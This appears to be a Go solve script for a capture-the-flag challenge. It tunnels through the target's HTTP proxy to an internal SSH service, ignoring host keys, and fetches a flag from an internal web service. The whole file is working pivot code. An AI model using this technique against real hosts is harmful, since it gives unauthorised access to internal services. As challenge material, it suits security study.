package // :3c

main

import (
	"bufio"
	"bytes"
	"fmt"
	"io"
	"log"
	"net/http"
	"net/url"
	"os"

	"golang.org/x/crypto/ssh"
	"golang.org/x/net/proxy"
)

func main() {
	if len(os.Args) != 2 {
		fmt.Println("provide target URL as argument, e.g http://127.0.0.1:8000")
		return
	}
	target := check1(url.Parse(os.Args[1]))

	var forward proxy.Dialer
	switch target.Scheme {
	case "http":
		forward = &direct{}
	case "https":
		forward = &httpsDialer{}
	default:
		log.Panicf("unrecongized scheme: %s", target.Scheme)
	}

	dialer := check1(newHTTPProxy(target, forward))

	sshClient := &ssh.ClientConfig{HostKeyCallback: ssh.InsecureIgnoreHostKey()}

	sshHost := "localhost:8022"
	sshHttpConn := check1(dialer.Dial("tcp", sshHost))

	sshConn, _, _, err := ssh.NewClientConn(sshHttpConn, sshHost, sshClient)
	check(err)

	channel, _, err := sshConn.OpenChannel("http", nil)
	check(err)

	flagURL := check1(url.Parse("http://localhost:1337/flag"))
	flagReq := &http.Request{Method: http.MethodGet, URL: flagURL}
	check(flagReq.Write(channel))

	rawRes := make([]byte, 1024)
	check1(channel.Read(rawRes))

	res := check1(http.ReadResponse(bufio.NewReader(bytes.NewBuffer(rawRes)), flagReq))
	flag := check1(io.ReadAll(res.Body))

	fmt.Println(string(flag))
}

func check(err error) {
	if err != nil {
		log.Panic(err)
	}
}

func check1[T any](arg1 T, err error) T {
	check(err)
	return arg1
}
